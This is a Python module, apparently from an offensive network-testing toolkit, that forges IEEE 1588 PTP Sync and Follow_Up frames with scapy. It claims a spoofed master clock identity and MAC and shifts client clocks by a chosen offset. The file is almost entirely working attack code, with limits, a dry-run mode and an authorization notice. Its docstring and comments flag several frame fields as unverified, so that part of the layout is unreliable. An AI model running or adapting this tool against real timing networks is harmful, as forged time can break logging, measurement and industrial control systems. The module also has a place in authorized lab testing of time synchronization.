"""PTP / IEEE 1588 spoofing: send forged Sync and Follow_Up messages that shift the clocks of the clients.

The Precision Time Protocol (IEEE 1588) synchronizes clocks by exchanging timing messages. In a two-step exchange,
the master sends Sync, then Follow_Up carrying the precise time at which Sync left it; a client takes that time as
the reference and corrects its clock. The default profiles do not authenticate these messages, so a host on the
segment can send a Sync and Follow_Up pair that claims a chosen time. A client that accepts the pair moves its
clock by the offset the attacker chose.

This module sends Sync and Follow_Up pairs from the operator's port, with a time offset chosen by the operator,
the domain, the clock identity, and the sequence number. In one-step mode it sends a single Sync that carries the
claimed time. The module does not read replies, does not run the delay measurement, and does not know the
master or the clients; the effect is seen on the clients' clocks and on any offset alarm they raise.

Frame layout: Ethernet II, EtherType 0x88F7, then the 34-octet PTP common header: transportSpecific and
messageType (1), versionPTP (1), messageLength (2), domainNumber (1), reserved (1), flagField (2), correctionField
(8), reserved (4), sourcePortIdentity (10), sequenceId (2), controlField (1), logMessageInterval (1). The body
follows: Sync carries originTimestamp (10); Follow_Up carries preciseOriginTimestamp (10).

Verified from sources: EtherType 0x88F7; the multicast destination 01-1B-19-00-00-00 and the peer-delay address
01-80-C2-00-00-0E; the common header of 34 octets with the transportSpecific and messageType nibbles in the first
octet and versionPTP in the second; messageType values Sync 0, Delay_Req 1, Follow_Up 8, Delay_Resp 9, Signaling
0xC and Management 0xD; versionPTP 2; messageLength counting the whole message; the TWO_STEP flag at bit 1 of the
first flagField octet; the correctionField as 8 octets.

NOT verified against the standard text: the 10-octet timestamp layout (48-bit seconds and 32-bit nanoseconds, as
the module writes it), the size of sourcePortIdentity (10 octets as the module writes it), the controlField values
(Sync 0 and Follow_Up 2 come from an older profile; the module writes them), transportSpecific (the module writes
0 for plain IEEE 1588; one source says a fixed 0x01 octet follows the EtherType on PTP over Ethernet, which the
module does not model), and the logMessageInterval (the module writes 0). The module marks them.

Intended only for networks you own or are explicitly authorized to test. A shifted clock can break logging,
measurement and control loops that depend on time. Run it only on a lab timing network.
"""

from __future__ import annotations

import struct
import threading
import time
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_PTP = 0x88F7
DEFAULT_DESTINATION = "01:1b:19:00:00:00"
MSG_SYNC = 0x0
MSG_FOLLOW_UP = 0x8
CONTROL_SYNC = 0x0                   # NOT verified for the current standard; older profile value
CONTROL_FOLLOW_UP = 0x2              # NOT verified for the current standard; older profile value
FLAG_TWO_STEP = 0x02                 # bit 1 of the first flagField octet
HEADER_LENGTH = 34
TIMESTAMP_LENGTH = 10                # NOT verified: 48-bit seconds and 32-bit nanoseconds as written here
MAX_OFFSET_NS = 10**12               # operator limit: plus or minus 1000 seconds
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class PtpConfig:
    iface: str                          # operator interface, on the timing network under test
    destination: str = DEFAULT_DESTINATION
    source_mac: str = ""                # Ethernet source = the master MAC claimed; empty = this interface's MAC
    domain: int = 0                     # domainNumber, 0 to 255
    transport_specific: int = 0         # 0 to 15; NOT verified for PTP over Ethernet
    clock_identity: bytes = bytes.fromhex("001122fffe334455")  # 8 octets, the claimed master identity
    port_number: int = 1                # 0 to 65535
    offset_ns: int = 5_000_000_000      # time shift the clients should apply, -1e12 to 1e12 nanoseconds
    base_time_ns: int | None = None     # claimed time base; None = this host's clock
    one_step: bool = False              # one Sync with the claimed time, instead of Sync plus Follow_Up
    sequence_start: int = 0             # first sequenceId, 0 to 65535
    count: int = 3                      # Sync (and Follow_Up) messages to send, 1 to 20
    interval: float = 0.5               # seconds between messages
    dry_run: bool = False               # build messages but do not send them

    def __post_init__(self) -> None:
        if len(bytes.fromhex(self.destination.replace(":", ""))) != 6:
            raise ValueError("The destination must be a 6-octet MAC address.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 0 <= self.domain <= 0xFF:
            raise ValueError("The domain number must be between 0 and 255.")
        if not 0 <= self.transport_specific <= 0xF:
            raise ValueError("The transportSpecific value must be between 0 and 15.")
        if len(self.clock_identity) != 8:
            raise ValueError("The clock identity must be 8 octets.")
        if not 0 <= self.port_number <= 0xFFFF:
            raise ValueError("The port number must be a 16-bit value.")
        if not -MAX_OFFSET_NS <= self.offset_ns <= MAX_OFFSET_NS:
            raise ValueError("The offset must be between -1000 and 1000 seconds.")
        if self.base_time_ns is not None and self.base_time_ns < 0:
            raise ValueError("The base time must not be negative.")
        if not 0 <= self.sequence_start <= 0xFFFF:
            raise ValueError("The sequence number must be a 16-bit value.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class PtpStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def encode_timestamp(time_ns: int) -> bytes:
    """Timestamp as 10 octets: seconds (6) and nanoseconds (4). The layout is NOT verified."""
    seconds, nanoseconds = divmod(time_ns, 1_000_000_000)
    return seconds.to_bytes(6, "big") + struct.pack(">I", nanoseconds)


def build_ptp_message(config: PtpConfig, message_type: int, sequence: int, flags: int, control: int,
                      body: bytes) -> bytes:
    """34-octet common header followed by the body. messageLength counts the header and the body."""
    header = struct.pack(
        ">BBHBBH",
        ((config.transport_specific & 0xF) << 4) | (message_type & 0xF),
        2,                                  # versionPTP 2
        HEADER_LENGTH + len(body),
        config.domain,
        0,                                  # reserved
        flags << 8,                         # flagField: first octet holds the TWO_STEP bit
    )
    header += b"\x00" * 8                   # correctionField
    header += b"\x00" * 4                   # reserved
    header += config.clock_identity + struct.pack(">H", config.port_number)  # sourcePortIdentity
    header += struct.pack(">HBB", sequence & 0xFFFF, control, 0)  # sequenceId, controlField, logMessageInterval
    return header + body


def claimed_time_ns(config: PtpConfig) -> int:
    base = config.base_time_ns if config.base_time_ns is not None else time.time_ns()
    return base + config.offset_ns


def build_ptp_frame(config: PtpConfig, source_mac: str, message: bytes) -> Packet:
    """Ethernet II frame with EtherType 0x88F7 and the PTP message."""
    return Ether(src=normalize_unicast_mac(source_mac), dst=config.destination, type=ETHERTYPE_PTP) / Raw(
        load=message
    )


def ptp_messages(config: PtpConfig, sequence: int, claimed_ns: int) -> list[bytes]:
    """The messages for one exchange: a two-step Sync and Follow_Up, or a single one-step Sync."""
    if config.one_step:
        body = encode_timestamp(claimed_ns)
        return [build_ptp_message(config, MSG_SYNC, sequence, 0x00, CONTROL_SYNC, body)]
    sync = build_ptp_message(config, MSG_SYNC, sequence, FLAG_TWO_STEP, CONTROL_SYNC, b"\x00" * TIMESTAMP_LENGTH)
    follow_up = build_ptp_message(config, MSG_FOLLOW_UP, sequence, 0x00, CONTROL_FOLLOW_UP,
                                  encode_timestamp(claimed_ns))
    return [sync, follow_up]


def run_ptp_spoofing(
    config: PtpConfig,
    stop_event: threading.Event,
    on_progress: Callable[[PtpStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> PtpStats:
    """Send `count` exchanges, one per interval, unless `stop_event` is set. Each exchange is a message pair (or
    one message in one-step mode) with the same sequence number.
    """
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    mode = "one-step Sync" if config.one_step else "two-step Sync and Follow_Up"
    summary = f"{config.count} {mode} exchange(s) in domain {config.domain}, shift {config.offset_ns} ns"

    if config.dry_run:
        stats = PtpStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    stats = PtpStats(source_mac=mac)
    for i in range(config.count):
        if stop_event.is_set():
            break
        claimed = claimed_time_ns(config)
        for message in ptp_messages(config, config.sequence_start + i, claimed):
            send(build_ptp_frame(config, mac, message), iface=config.iface, verbose=False)
            stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} PTP message(s) in {summary}. Check the clients' clock offset and any time alarm; "
        "this module does not read the replies or run the delay measurement."
    )
    on_progress(replace(stats))
    return stats
